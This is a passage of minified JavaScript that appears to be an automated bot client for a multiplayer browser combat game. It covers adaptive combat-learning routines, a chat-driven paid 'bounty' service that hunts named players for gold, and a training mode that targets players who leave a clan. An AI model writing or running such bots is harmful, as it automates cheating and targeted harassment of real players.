    if (M > 0.0028) botFightSuccessStreak = Math.min(24, botFightSuccessStreak + 1), botFightFailStreak = Math.max(0, botFightFailStreak - 1); else if (M < -0.0028) botFightFailStreak = Math.min(24, botFightFailStreak + 1), botFightSuccessStreak = Math.max(0, botFightSuccessStreak - 1); else botFightSuccessStreak = Math.max(0, botFightSuccessStreak - 1), botFightFailStreak = Math.max(0, botFightFailStreak - 1);
    let b2c = q > 0.003 && q >= K * 0.85, b2d = b2c && botFightSuccessStreak >= 2,
        b2e = Math.max(1, Math.min(7, 1 + Math.floor(botFightSuccessStreak / 1.5) + Math.min(3, Math.floor(Math.max(0, botCombatLearn) / 5)))),
        b2f = Math.max(1, Math.min(5.8, 1.2 + botFightSuccessStreak * .2 + Math.max(0, botCombatLearn) * .09 + Math.max(0, botFightOutcomeEma) * .86));
    if (b2d) {
        if (Y && Y !== "none" && botAdjustUtilityLearn(Y, b2e, b2f)) W = !0;
        if (Y && Y !== "none" && $ && $ !== "none") {
            let b2g = Math.max(1, b2e - 1);
            if (botAdjustUtilityLearn(Y + "|a:" + $, b2g, b2f + .2)) W = !0
        }
        if (botFightSuccessStreak >= 4 && q > 0.01 && K < 0.012 && botCombatLearn < 34) {
            let b2h = botCombatLearn;
            botCombatLearn = Math.min(34, botCombatLearn + (q > .02 ? 3 : 2));
            if (botCombatLearn !== b2h) W = !0
        }
    }
    if (botFightSuccessStreak >= 4 && botCombatLearn < 34) botCombatLearn = Math.min(34, botCombatLearn + 1), botFightSuccessStreak = 2;
    if (botFightFailStreak >= 2 && botCombatLearn > -34) botCombatLearn = Math.max(-34, botCombatLearn - 2), botFightFailStreak = 1;
    if (botCombatLearn !== B) W = !0;
    let b2i = 0;
    if (q > .025) b2i = 3; else if (q > .012) b2i = 2; else if (q > .003) b2i = 1;
    if (b2i > 0) {
        let b2j = Math.max(1, Math.min(6.4, 1.06 + q * 34 + Math.max(0, botFightOutcomeEma) * .72 + Math.max(0, botContinuousDamageLearn) * .028 + b2o * 10)),
            b2k = Math.max(1, Math.min(5.8, 1 + q * 30 + Math.max(0, botFightOutcomeEma) * .56 + Math.max(0, botContinuousDamageLearn) * .02 + b2o * 8)),
            b2l = Math.max(1, b2i - (K > q + .01 ? 1 : 0)),
            b2m = $ === "sword" || $ === "spike" || $ === "trap" || $ === "boost" || $ === "musket" || $ === "sniper" || $ === "bat";
        if (Y && Y !== "none" && botAdjustUtilityLearn(Y + "|dmg", b2i, b2j)) W = !0;
        if (Y && Y !== "none" && b2l > 0 && botAdjustUtilityLearn(Y, b2l, b2k)) W = !0;
        if (Y && Y !== "none" && $ && $ !== "none" && b2m && botAdjustUtilityLearn(Y + "|a:" + $, b2i, b2j + .22)) W = !0;
        if ($ && $ !== "none" && b2m && botAdjustActionMemory("pvp|a:" + $, 1.6 + Math.min(8.6, q * 120), Q)) W = !0
    }
    if (Y && Y !== "none") {
        let O = 0;
        if (M > .008) O += 1; else if (M < -.008) O -= 1;
        if (K > .02 && q < .008) O -= 1;
        if (q > .018 && K < .01) O += 1;
        O = Math.max(-2, Math.min(2, O));
        if (O !== 0 && botAdjustUtilityLearn(Y, O, b1 * 1.18)) W = !0
    }
    if (Y && Y !== "none" && $ && $ !== "none") {
        let O = Y + "|a:" + $, b0 = 0;
        if (q > K + 0.006) b0 += 1; else if (K > q + 0.006) b0 -= 1;
        if (K > 0.02 && q < 0.006) b0 -= 1;
        if ($ === "food" && K > 0.01) b0 -= 2;
        if (($ === "trap" || $ === "spike" || $ === "boost") && q < 0.004 && K > 0.012) b0 -= 1;
        if (($ === "musket" || $ === "sniper") && J.dist > 220 && q > 0.006 && K < 0.014) b0 += 1;
        if (($ === "musket" || $ === "sniper") && J.dist < 170 && K > q + 0.004) b0 -= 2;
        if ($ === "sword" && J.dist < 180 && q > 0.01 && K < 0.008) b0 += 1;
        if ($ === "heal" && K > 0.02 && q < 0.006) b0 -= 1;
        b0 += Math.max(-2, Math.min(2, Math.round(M * 140)));
        if (botFightSuccessStreak >= 3) b0 += 1;
        if (botFightFailStreak >= 2) b0 -= 1;
        b0 = Math.max(-5, Math.min(5, b0));
        if (b0 !== 0 && botAdjustUtilityLearn(O, b0, b2 * 1.14)) W = !0
    }
    if (M < -0.009) {
        let O = Math.max(1.2, Math.min(8.4, 1.9 + Math.abs(M) * 42 + Math.max(0, -botFightOutcomeEma) * 1.55));
        if (Y && Y !== "none" && botAdjustUtilityLearn(Y, -3, O)) W = !0;
        if (Y && Y !== "none" && $ && $ !== "none" && botAdjustUtilityLearn(Y + "|a:" + $, -4, O + .6)) W = !0;
        if ($ && $ !== "none" && botAdjustActionMemory("pvp|a:" + $, -4.2 - Math.min(9.8, Math.abs(M) * 140), Q)) W = !0;
        if (Y && Y !== "none" && botAdjustUtilityLearn("pvp|plan:" + (botPlan || "balanced"), -2, Math.max(1, O * .9))) W = !0;
        if (K > q + 0.008) {
            if (botAdjustUtilityLearn("pvp|a:heal", 1, Math.max(1, O * .62))) W = !0;
            if (botAdjustActionMemory("pvp|a:heal", 1.8 + Math.min(6, K * 120), Q)) W = !0
        }
    } else if (M > 0.014) {
        let O = Math.max(1, Math.min(5.2, 1.2 + M * 30 + Math.max(0, botFightOutcomeEma) * .85));
        if (Y && Y !== "none" && botAdjustUtilityLearn("pvp|plan:" + (botPlan || "balanced"), 1, O)) W = !0;
        if ($ && $ !== "none" && botAdjustActionMemory("pvp|a:" + $, 1.4 + Math.min(4.8, M * 90), Q)) W = !0
    }
    if (botVisionLearnLock) {
        let b2b = botEnemyActionFromItem(J.target.item ? J.target.item.name || "" : "", !!botEnemyNearTrap(J, 62));
        if (M < -0.006) {
            let O = 0.55 + Math.min(.65, Math.abs(M) * 25);
            if (botAdjustEnemySkill(H, O * enemyLearnBlend)) W = !0
        } else if (M > 0.01) {
            let O = -(0.26 + Math.min(.45, M * 20));
            if (botAdjustEnemySkill(H, O * enemyLearnBlend)) W = !0
        }
        if (H0 && H0 !== "none") {
            let O = Math.max(0, botEnemySkillBias(H));
            if (botEnemyStyleSeenCount(H0) < 3000) botEnemyStyleSeen[H0] = Math.max(0, Math.min(3000, botEnemyStyleSeenCount(H0) + 1));
            if (M < -0.006) {
                if (b2b && botAdjustEnemyStyleLearn(H0 + "|a:" + b2b, 1 * enemyLearnBlend, Math.max(.85, 1 + O * (.08 * enemyLearnBlend)))) W = !0;
                if ($ && $ !== "none" && botAdjustEnemyStyleLearn(H0 + "|a:" + $, -1 * enemyLearnBlend, Math.max(.85, b2a * .85))) W = !0;
                if (Y && Y !== "none" && botAdjustEnemyStyleLearn(H0 + "|plan:" + botPlan, 1 * enemyLearnBlend, Math.max(.85, 1 + O * (.05 * enemyLearnBlend)))) W = !0
            } else if (M > 0.008) {
                if ($ && $ !== "none" && botAdjustEnemyStyleLearn(H0 + "|a:" + $, 1 * enemyLearnBlend, Math.max(.85, b2 * .85))) W = !0;
                if (b2b && b2b !== $ && botAdjustEnemyStyleLearn(H0 + "|a:" + b2b, -1 * enemyLearnBlend, Math.max(.85, b1 * .75))) W = !0;
                if (Y && Y !== "none" && botAdjustEnemyStyleLearn(H0 + "|plan:" + botPlan, -1 * enemyLearnBlend, Math.max(.85, b1 * .72))) W = !0
            }
        }
    } else if (Y && Y !== "none" && botAdjustUtilityLearn(Y + "|vision", -1, 1.2)) W = !0;
    let O = Math.max(1, Math.ceil((botFightSpikeCount + 1) * 0.6)),
        b3 = botFightTrapCount < O, b4 = !botEnemyNearTrap(J, 62),
        b5 = q < 0.005 && K > 0.008 && b3 && b4;
    if (b5) {
        if (!botFightUnderperformSince) botFightUnderperformSince = Q;
        if (Q - botFightUnderperformSince >= 700 && Q - botFightLastPenaltyAt >= 900) {
            botFightLastPenaltyAt = Q;
            let b6 = botCombatLearn, b7 = botTrapLearn, b8 = 1.45 + b0 * .55;
            botCombatLearn = Math.max(-34, botCombatLearn - 4);
            botTrapLearn = Math.max(-24, botTrapLearn - 3);
            if (botCombatLearn !== b6 || botTrapLearn !== b7) W = !0;
            if (Y && Y !== "none" && botAdjustUtilityLearn(Y, -2, b8)) W = !0;
            if (Y && Y !== "none" && $ && $ !== "none" && botAdjustUtilityLearn(Y + "|a:" + $, -2, b8 + .3)) W = !0
        }
    } else botFightUnderperformSince = 0;
    botFightPrevEnemyHealth = F, botFightPrevSelfHealth = G, botFightLastLearnAt = Q;
    if (W) botSaveSpikeMemory()
}

function botLearnFromHeal(Q) {
    if (!botHealEvalUntil || Q < botHealEvalUntil || !A) return;
    let J = A.health || 1, Y = Math.max(0, J - botHealEvalStartHealth), $ = botHealLearn, H = !1,
        F = !!botHealEvalThreat, G = botHealEvalStartHealth < .72, q = F || botHealEvalStartHealth > 0.9 || J < botHealEvalStartHealth - 0.03 || G && Y < 0.018;
    if (Y > 0.1) botHealLearn = Math.min(26, botHealLearn + (F ? 4 : 3)); else if (Y > 0.065) botHealLearn = Math.min(26, botHealLearn + (F ? 3 : 2)); else if (Y > 0.03) botHealLearn = Math.min(26, botHealLearn + (F ? 2 : 1)); else if (q) botHealLearn = Math.max(-26, botHealLearn - (F ? G ? 3 : 2 : G ? 2 : 1));
    if (Y > .03) H = botStatBump("healGood", 1); else if (q) H = botStatBump("healBad", 1);
    botHealEvalUntil = 0, botHealEvalStartHealth = 1, botHealEvalThreat = !1;
    if (botHealLearn !== $ || H) botSaveSpikeMemory()
}

function botLearnFromBoostSpike(Q) {
    if (!botBoostSpikeEvalUntil || Q < botBoostSpikeEvalUntil || !A) return;
    let J = A.health || 1, Y = botBoostSpikeLearn, $ = Math.max(0, botBoostSpikeEvalStartHealth - J),
        H = botNearestDangerHazard(150), F = !!(H && H.target && (H.target.type === V.spike || H.target.type === V.spike1 || H.target.type === V.spike2) && !botIsOwnHazard(H.target) && H.dist < 132), G = !1;
    if ($ > 0.012 && F) botBoostSpikeLearn = Math.min(52, botBoostSpikeLearn + ($ > 0.05 ? 3 : 2)); else if ($ < 0.006 && botBoostSpikeLearn > 0) botBoostSpikeLearn = Math.max(0, botBoostSpikeLearn - 1);
    if ($ > .012 && F) G = botStatBump("boostGood", 1); else if ($ < .006 || $ > .02 && !F) G = botStatBump("boostBad", 1);
    botBoostSpikeEvalUntil = 0, botBoostSpikeEvalStartHealth = 1;
    if (botBoostSpikeLearn !== Y || G) botSaveSpikeMemory()
}

function botLearnFromDanger(Q) {
    if (!A) return;
    let J = A.health || 1;
    if (!botDangerLastHealth || !Number.isFinite(botDangerLastHealth)) botDangerLastHealth = J;
    let Y = J < botDangerLastHealth - 0.012, $ = botDangerLearn, H = botNearestDangerHazard(120 + Math.max(0, botDangerLearn) * 6),
        F = !!(H && H.typeKey), G = !1, q0 = botNearbyCannonThreat(640), K0 = botNearbyEnemySniperThreat(680),
        b0 = !!(H && H.dist < 130), b1 = q0.count > 0 && q0.dist < 620, b2 = K0.count > 0 && K0.dist < 640;
    if (Y && (b0 || b1 || b2)) {
        botDangerLearn = Math.min(40, botDangerLearn + (b0 ? 2 : 1)), botDangerLastDamageAt = Q;
        if (b0 && F) {
            let q = H.dist < 72 ? 3 : 2;
            if (botAdjustHazardTypeLearn(H.typeKey, q)) G = !0
        }
        if (b1) {
            let q = q0.count >= 3 ? 3 : 2;
            if (q0.dist < 230) q++;
            if (botAdjustHazardTypeLearn("cannon", q)) G = !0
        }
        if (b2) {
            let q = K0.count >= 2 ? 3 : 2;
            if (K0.dist < 260) q++;
            if (botAdjustHazardTypeLearn("sniper", q)) G = !0
        }
    } else if (!Y && botDangerLearn > 0 && Q - botDangerLastDamageAt > 9000) {
        botDangerLearn = Math.max(0, botDangerLearn - 1), botDangerLastDamageAt = Q
    }
    if (!Y && Q - botDangerLastDamageAt > 13000 && Q - botDangerTypeDecayAt > 2200) {
        botDangerTypeDecayAt = Q;
        for (let q in botDangerTypeLearn) {
            let K = Number(botDangerTypeLearn[q] || 0), B = K;
            if (K > 0) K -= .5; else if (K < 0) K += .5;
            if (K !== B) {
                if (Math.abs(K) < .05) delete botDangerTypeLearn[q]; else botDangerTypeLearn[q] = K;
                G = !0
            }
        }
    }
    botDangerLastHealth = J;
    if (botDangerLearn !== $ || G) botSaveSpikeMemory()
}

function botCurrentActionHint(Q = Date.now()) {
    let J = Number(Q);
    if (!Number.isFinite(J) || J <= 0) J = Date.now();
    if (botActionLastRecordKey && J - botActionLastRecordAt < 1600) {
        let Y = botNormalizeFightAction(String(botActionLastRecordKey).split("|")[0] || "none");
        if (botIsLearnablePvpAction(Y)) return Y
    }
    if (!A || !A.item) return "evade";
    let Q0 = A.item.name || "";
    if (A.item.isFood || Q0.includes("Apple") || Q0.includes("Cookie")) return "heal";
    if (Q0.includes("Booster")) return "boost";
    if (Q0.includes("Trap")) return "trap";
    if (Q0.includes("Spike") || Q0.includes("Stinger") || Q0.includes("Toxic")) return "spike";
    if (Q0.includes("Bat")) return "bat";
    if (Q0.includes("Musket") || Q0.includes("Sniper") || Q0.includes("Gunner")) return "musket";
    if (Q0.includes("Sword") || Q0.includes("Hammer") || Q0.includes("Axe")) return "sword";
    return "evade"
}

function botLearnFromLowHpDrop(Q, J = null, Y = "pvp", $ = "none", H = 0) {
    if (!A) return;
    let F = A.health || 1;
    if (F >= .5) return;
    let G = Number(H);
    if (!Number.isFinite(G) || G < 0) G = 0;
    let q = Math.max(.85, Math.min(3.4, 1 + G * 13 + Math.max(0, .5 - F) * 4.8)),
        K = botNormalizeFightAction($);
    if (!botIsLearnablePvpAction(K)) K = botCurrentActionHint(Q);
    let B = Y && Y !== "none" ? Y : "pvp", W = !1, M = botDangerLearn;
    botDangerLearn = Math.min(40, botDangerLearn + (F < .38 || G > .11 ? 2 : 1));
    if (botDangerLearn !== M) W = !0;
    if (K && K !== "none" && K !== "heal" && K !== "food") {
        let N = -(0.78 + q * .62);
        if (botAdjustActionMemory("pvp|a:" + K, N, Q)) W = !0;
        if (B !== "pvp" && botAdjustActionMemory(B + "|a:" + K, N * .82, Q)) W = !0;
        if (botAdjustUtilityLearn(B + "|a:" + K, -1, Math.max(.9, .96 + q * .35))) W = !0
    }
    if (B !== "none" && botAdjustUtilityLearn(B, -1, Math.max(.85, .92 + q * .22))) W = !0;
    let O = botNearestDangerHazard(160 + Math.max(0, botDangerLearn) * 6);
    if (O && O.typeKey) {
        let P = O.dist < 78 ? 3 : O.dist < 120 ? 2 : 1;
        if (botAdjustHazardTypeLearn(O.typeKey, P)) W = !0
    }
    if (J && J.target) {
        let P = J.target.item ? J.target.item.name || "" : "";
        if (P.includes("Musket") || P.includes("Sniper") || P.includes("Gunner")) {
            if (botAdjustHazardTypeLearn("sniper", J.dist < 260 ? 2 : 1)) W = !0
        } else if (P.includes("Cannon")) if (botAdjustHazardTypeLearn("cannon", J.dist < 280 ? 2 : 1)) W = !0;
        if (botEnemyNearTrap(J, 72) && botAdjustHazardTypeLearn("trap", 1)) W = !0
    }
    let X = J && J.target && J.target.item ? J.target.item.name || "" : "", U = botDeathStepKey({
            action: K || "none",
            dist: J && Number.isFinite(J.dist) ? J.dist : 999,
            hp: F,
            ehp: J && J.target ? J.target.health || 1 : 1,
            enemyWeap: botDeathEnemyWeaponClass(X),
            inTrap: !!botNearestTrapNearSelf(92),
            enemyTrapped: !!(J && botEnemyNearTrap(J, 62)),
            explosive: !!botNearestExplosiveThreat(220),
            stuck: !!(botStuckSince && Q - botStuckSince > (A.isSnow ? 820 : 560)),
            water: !!(J && botWouldEnterWater(J.nx, J.ny, 92)),
            holdingFood: !!(A.item && A.item.isFood)
        }), L = Math.max(0, Math.min(140, Number(botDeathStepLearn[U] || 0))),
        b0 = Math.max(0, Math.min(7000, Number(botDeathStepSeen[U] || 0))),
        b1 = Math.max(.9, Math.min(6.2, 1 + q * .9)),
        b2 = Math.max(0, Math.min(140, L + b1 * BOT_LEARN_INTENSITY * BOT_LEARN_FAIL_BONUS * .46));
    if (Math.abs(b2 - L) > .002) botDeathStepLearn[U] = b2, W = !0;
    let b3 = Math.max(0, Math.min(7000, b0 + 1));
    if (b3 !== b0) botDeathStepSeen[U] = b3, W = !0;
    if (W) botSaveSpikeMemory()
}

function botNormalizeBountyName(Q) {
    if (!Q) return "";
    return String(Q).trim().replace(/^@+/, "").replace(/\s+/g, "").toLowerCase()
}

function botBountyNameFromPlayer(Q) {
    if (!Q) return "";
    let J = Q.cleanedUsername || Q.username || Q.nick || "";
    return String(J || "").trim()
}

function botBountyNameMatchesPlayer(Q, J) {
    if (!Q || !J) return !1;
    let Y = botNormalizeBountyName(J);
    if (!Y) return !1;
    let $ = [Q.nick, Q.username, Q.cleanedUsername];
    for (let H = 0; H < $.length; H++) {
        let F = botNormalizeBountyName($[H]);
        if (F && F === Y) return !0
    }
    return !1
}

function botBountyFindTargetByName(Q) {
    if (!A || !Q) return null;
    let J = botNormalizeBountyName(Q);
    if (!J) return null;
    let Y = null, $ = Number.POSITIVE_INFINITY;
    for (let H = 0; H < eJ.length; H++) {
        let F = eJ[H];
        if (!F || F === A || F.isDead || !F.isActualPlayer) continue;
        if (botIsSameClanPlayer(F)) continue;
        if (!botBountyNameMatchesPlayer(F, J)) continue;
        let G = F.x - A.x, q = F.y - A.y, K = Math.hypot(G, q);
        if (K < $) $ = K, Y = {target: F, dx: G, dy: q, dist: K, nx: G / (K || 1), ny: q / (K || 1)}
    }
    return Y
}

function botBountyFindPlayerAnyById(J) {
    if (J === null || J === void 0 || J < 0) return null;
    for (let Q = 0; Q < eJ.length; Q++) {
        let Y = eJ[Q];
        if (!Y || Y === A || !Y.isActualPlayer || Y.id !== J) continue;
        return Y
    }
    if (!a) return null;
    for (let Q in a) {
        let Y = a[Q];
        if (!Y || !Y.player || Y.player === A || Y.player.id !== J) continue;
        return Y.player
    }
    return null
}

function botBountyLastSeenVector(Q = Date.now()) {
    if (!A || !botBountyContract || botBountyContract.state !== "active") return null;
    if (!Number.isFinite(botBountyContract.lastSeenX) || !Number.isFinite(botBountyContract.lastSeenY)) return null;
    if (!Number.isFinite(botBountyContract.lastSeenAt) || botBountyContract.lastSeenAt <= 0 || Q - botBountyContract.lastSeenAt > 120000) return null;
    let J = botBountyContract.lastSeenX - A.x, Y = botBountyContract.lastSeenY - A.y, $ = Math.hypot(J, Y) || 1;
    if ($ < 16) return null;
    return {target: null, dx: J, dy: Y, dist: $, nx: J / $, ny: Y / $}
}

function botBountyCurrentTarget(Q = Date.now()) {
    if (!botBountyContract || botBountyContract.state !== "active") return null;
    let J = botBountyFindTargetByName(botBountyContract.targetNorm);
    if (J && J.target) {
        botBountyContract.targetId = J.target.id;
        botBountyContract.lastSeenAt = Q;
        botBountyContract.lastSeenX = J.target.x;
        botBountyContract.lastSeenY = J.target.y
    }
    return J
}

function botBountyQuoteGold(Q, J = Date.now()) {
    let Y = 350 + Math.floor(Math.random() * 6) * 50;
    if (Math.max(0, botDangerLearn || 0) > 12) Y += 100;
    if ((vJ | 0) > 15000) Y += 100;
    if ((vJ | 0) > 35000) Y += 150;
    return Math.max(250, Math.min(3000, Y))
}

function botBountySendChatInput(Q) {
    if (!MY || !A) return !1;
    if (!DJ || typeof u5 !== "function" || typeof rJ !== "function") return !1;
    let J = String(Q || "").trim();
    if (!J) return !1;
    if (v && v.MAX_CHAT_LENGTH) J = J.slice(0, v.MAX_CHAT_LENGTH);
    if (!J) return !1;
    try {
        if (!DJ.classList.contains("show")) u5();
        DJ.value = J;
        let Y = DJ.value.trim();
        if (v && v.MAX_CHAT_LENGTH) Y = Y.slice(0, v.MAX_CHAT_LENGTH);
        if (!Y) {
            DJ.value = "";
            rJ();
            return !1
        }
        w(new Uint8Array([z.iChat, ...new TextEncoder().encode(Y)]));
        DJ.value = "";
        rJ();
        return !0
    } catch ($) {
        try {
            DJ.value = "";
            if (DJ.classList.contains("show")) rJ()
        } catch (H) {
        }
    }
    return !1
}

function botBountyChat(Q, J = Date.now(), Y = 500) {
    if (!MY || !A) return !1;
    let $ = String(Q || "").trim();
    if (!$) return !1;
    if (v && v.MAX_CHAT_LENGTH) $ = $.slice(0, v.MAX_CHAT_LENGTH);
    if (!$) return !1;
    let H = Math.max(0, Y - (J - botBountyLastChatAt)), F = Math.max(0, 260 - (J - botLastBotChatAt));
    if (H > 0 || F > 0) {
        let G = Math.max(120, H, F);
        botBountyQueuedChat = $, botBountyQueuedAt = J + G;
        setTimeout(() => {
            if (botBountyQueuedChat !== $ || !bountyBotEnabled) return;
            botBountyChat($, Date.now(), 0)
        }, G + 24);
        return !1
    }
    botBountyLastChatAt = J, botLastBotChatAt = J;
    if (botBountyQueuedChat === $) botBountyQueuedChat = "", botBountyQueuedAt = 0;
    if (!botBountySendChatInput($)) w(new Uint8Array([z.iChat, ...new TextEncoder().encode($)]));
    return !0
}

function botBountyClearContract(Q = !1) {
    if (!botBountyContract) return;
    if (!Q) botBountyChat("Bounty canceled", Date.now(), 320);
    botBountyContract = null
}

function botBountyParseCommand(Q) {
    let J = String(Q || "").trim();
    if (!J) return "";
    J = J.replace(/\s+/g, " ");
    let Y = J.match(/(?:^|\s)ai\s*bot(?:\s*[:,\-])?\s*go\s*kill\s+(.+)$/i);
    if (!Y) Y = J.match(/(?:^|\s)ai\s*bot(?:\s*[:,\-])?\s*kill\s+(.+)$/i);
    if (!Y) return "";
    let $ = String(Y[1] || "").trim().replace(/^@+/, "").replace(/^[\s:,\-]+/, "");
    if (!$) return "";
    let H = v && Number.isFinite(v.MAX_NICKNAME_LENGTH) ? v.MAX_NICKNAME_LENGTH : 24;
    return $.slice(0, Math.max(1, H))
}

function botHandleBountyChatCommand(Q, J, Y = Date.now()) {
    if (!bountyBotEnabled || !MY || !A) return;
    if (!Q || Q.id === void 0) return;
    if (Q !== A && !Q.isActualPlayer) return;
    let $ = botBountyParseCommand(J);
    if (!$) return;
    let H = botNormalizeBountyName($);
    if (!H) return;
    let F0 = Number(Q.id);
    if (!Number.isFinite(F0)) return;
    if (A.id !== void 0 && F0 === A.id) {
        let M = botBountyQuoteGold(H, Y);
        botBountyChat("Bounty " + $ + ": pay EXACT " + M + " gold", Y, 220);
        return
    }
    if (botBountyNameMatchesPlayer(A, H)) {
        botBountyChat("I won't target myself", Y, 320);
        return
    }
    let F = a && a[F0] ? a[F0] : null;
    if (!F) {
        botBountyChat("Bounty via clan gifts only", Y, 320);
        return
    }
    if (botBountyContract) {
        if (botBountyContract.state === "active") {
            botBountyChat("Busy hunting " + botBountyContract.targetName, Y, 320);
            return
        }
        if (botBountyContract.state === "awaiting_payment") {
            if (botBountyContract.issuerId === F0) {
                let M = Math.max(0, Math.ceil((botBountyContract.priceGold || 0) - (botBountyContract.paidGold || 0)));
                botBountyChat("Pay EXACT " + M + " gold to start", Y, 320)
            } else botBountyChat("Busy with another contract", Y, 320);
            return
        }
    }
    let G = botBountyQuoteGold(H, Y), q = botBountyNameFromPlayer(Q) || F.playerName || ("#" + F0);
    botBountyContract = {
        issuerId: F0,
        issuerName: q,
        targetName: $,
        targetNorm: H,
        priceGold: G,
        paidGold: 0,
        goldCursor: vJ | 0,
        createdAt: Y,
        expiresAt: Y + 180000,
        activeAt: 0,
        state: "awaiting_payment",
        targetId: -1,
        lastSeenAt: 0,
        lastSeenX: 0,
        lastSeenY: 0
    };
    botBountyChat("Bounty " + $ + ": pay EXACT " + G + " gold", Y, 220)
}

function botHandleBountyGift(Q, J = Date.now()) {
    if (!bountyBotEnabled || !botBountyContract || botBountyContract.state !== "awaiting_payment") return;
    if (!Q) return;
    let Y = Number(Q.playerId);
    if (!Number.isFinite(Y) || Y !== botBountyContract.issuerId) return;
    setTimeout(() => {
        if (!botBountyContract || botBountyContract.state !== "awaiting_payment" || botBountyContract.issuerId !== Y) return;
        let $ = botBountyContract.goldCursor | 0, H = vJ | 0, F = Math.max(0, H - $);
        botBountyContract.goldCursor = H;
        if (F <= 0) {
            botBountyChat("Payment must include gold", Date.now(), 700);
            return
        }
        let G = Math.max(0, (botBountyContract.priceGold | 0) - (botBountyContract.paidGold | 0));
        if (F > G) {
            botBountyChat("Too much. Pay EXACT " + G + " gold", Date.now(), 520);
            return
        }
        botBountyContract.paidGold = Math.max(0, (botBountyContract.paidGold | 0) + F);
        if (botBountyContract.paidGold === botBountyContract.priceGold) {
            botBountyContract.state = "active";
            botBountyContract.activeAt = Date.now();
            botBountyContract.expiresAt = botBountyContract.activeAt + 900000;
            botForcedPvpUntil = Math.max(botForcedPvpUntil, botBountyContract.activeAt + 8000);
            botBountyChat("Contract accepted. Hunting " + botBountyContract.targetName, botBountyContract.activeAt, 220);
            return
        }
        let q = Math.max(0, (botBountyContract.priceGold | 0) - (botBountyContract.paidGold | 0));
        botBountyChat("Need EXACT " + q + " more gold", Date.now(), 520)
    }, 120)
}

function botBountyTick(Q = Date.now()) {
    if (botBountyQueuedChat && Q >= botBountyQueuedAt) botBountyChat(botBountyQueuedChat, Q, 0);
    if (!bountyBotEnabled || !botBountyContract) return;
    if (botBountyContract.state === "awaiting_payment") {
        if (Q > botBountyContract.expiresAt) {
            botBountyChat("Bounty offer expired", Q, 320);
            botBountyContract = null
        }
        return
    }
    if (botBountyContract.state !== "active") return;
    if (Q > botBountyContract.expiresAt) {
        botBountyChat("Bounty expired", Q, 320);
        botBountyContract = null;
        return
    }
    botForcedPvpUntil = Math.max(botForcedPvpUntil, Q + 1200);
    let J = botBountyCurrentTarget(Q);
    if (J && J.target) return;
    if (botBountyContract.targetId !== -1) {
        let Y = botBountyFindPlayerAnyById(botBountyContract.targetId);
        if (Y && Y.isDead) {
            botBountyChat("Bounty done: " + botBountyContract.targetName, Q, 220);
            botBountyContract = null
        }
    }
}

function botResetTrainTarget() {
    botTrainTargetId = -1, botTrainTargetName = "", botTrainTargetSetAt = 0, botTrainTargetExpiresAt = 0, botTrainTargetLastSeenAt = 0, botTrainSampleAt = 0, botTrainSamples = 0, botTrainSpikeSamples = 0, botTrainTrapSamples = 0, botTrainMeleeSamples = 0, botTrainRangedSamples = 0, botTrainLastHintAt = 0, botTrainLastHintType = ""
}

function botSetTrainTarget(J, Q = "", Y = Date.now()) {
    let $ = Number(J), H = Number(Y);
    if (!Number.isFinite($) || $ < 0) return !1;
    if (!Number.isFinite(H) || H <= 0) H = Date.now();
    if (A && A.id !== void 0 && Number(A.id) === $) return !1;
    if (botTrainTargetId !== $) botResetTrainTarget();
    botTrainTargetId = $, botTrainTargetSetAt = H, botTrainTargetExpiresAt = H + 18e5;
    let F = String(Q || "").trim();
    if (F) botTrainTargetName = F;
    botTrackedEnemyId = $, botTrackedLostUntil = Math.max(botTrackedLostUntil, H + 2600), botForcedPvpUntil = Math.max(botForcedPvpUntil, H + 1800);
    return !0
}

function botHandleClanMemberLeftForTraining(J, Q = Date.now()) {
    if (!trainBotEnabled || !J) return !1;
    let Y = Number(J.playerId);
    if (!Number.isFinite(Y) || Y < 0) return !1;
    return botSetTrainTarget(Y, J.playerName || "", Q)
}

function botTrainTargetVector(Q = Date.now()) {
    if (!trainBotEnabled || botTrainTargetId < 0 || !A) return null;
    let J = Number(Q);
    if (!Number.isFinite(J) || J <= 0) J = Date.now();
    if (botTrainTargetExpiresAt > 0 && J > botTrainTargetExpiresAt) {
        botResetTrainTarget();
        return null
    }
    let Y = botEnemyById(botTrainTargetId);
    if (Y && Y.target) {
        botTrainTargetLastSeenAt = J;
        if (!botTrainTargetName) botTrainTargetName = botScreenNickForTarget(Y) || Y.target.nick || Y.target.username || "";
        return Y
    }
    if (botTrainTargetLastSeenAt > 0 && J - botTrainTargetLastSeenAt > 12e4) botResetTrainTarget();
    return null
}

function botTrainObserveTarget(Q, J = Date.now()) {
    if (!trainBotEnabled || !Q || !Q.target || Q.target.id !== botTrainTargetId) return;
    let Y = Number(J);
    if (!Number.isFinite(Y) || Y <= 0) Y = Date.now();
    if (Y - botTrainSampleAt < 260) return;
    botTrainSampleAt = Y, botTrainTargetLastSeenAt = Y;
    let $ = botEnemyActionFromItem(Q.target.item ? Q.target.item.name || "" : "", !!botEnemyNearTrap(Q, 62));
    botTrainSamples = Math.max(0, Math.min(5e3, botTrainSamples + 1));
    if ($ === "spike") botTrainSpikeSamples = Math.max(0, Math.min(5e3, botTrainSpikeSamples + 1)); else if ($ === "trap") botTrainTrapSamples = Math.max(0, Math.min(5e3, botTrainTrapSamples + 1)); else if ($ === "musket" || $ === "sniper") botTrainRangedSamples = Math.max(0, Math.min(5e3, botTrainRangedSamples + 1)); else if ($ === "sword" || $ === "bat") botTrainMeleeSamples = Math.max(0, Math.min(5e3, botTrainMeleeSamples + 1));
    if (botTrainSamples > 280) {
        botTrainSamples = Math.max(120, Math.floor(botTrainSamples * .8)), botTrainSpikeSamples = Math.floor(botTrainSpikeSamples * .8), botTrainTrapSamples = Math.floor(botTrainTrapSamples * .8), botTrainMeleeSamples = Math.floor(botTrainMeleeSamples * .8), botTrainRangedSamples = Math.floor(botTrainRangedSamples * .8)
    }
}

function botTrainTargetLevel(Q = null) {
    if (!trainBotEnabled || botTrainTargetId < 0) return 1;
    let J = Math.max(1, botTrainSamples), Y = botTrainSpikeSamples / J, $ = botTrainTrapSamples / J, H = botTrainMeleeSamples / J,
        F = botTrainRangedSamples / J, G = (Y > .05 ? 1 : 0) + ($ > .05 ? 1 : 0) + (H > .08 ? 1 : 0) + (F > .08 ? 1 : 0),
        q = G / 4, K = Math.max(0, Math.min(1, (Y + $ * 1.1) * 2.1)), B = Math.min(1, J / 80),
        W = botNNPosNorm(botEnemySkillBias(botTrainTargetId) + 42, 84), M = .4 * W + .35 * K + .25 * q * B;
    if (Q && Q.target && Number.isFinite(Q.target.health)) M += (1 - Math.max(0, Math.min(1, Q.target.health || 1))) * .04;
    return Math.max(.12, Math.min(1, M))
}

function botTrainMaybeCoach(Q, J = Date.now()) {
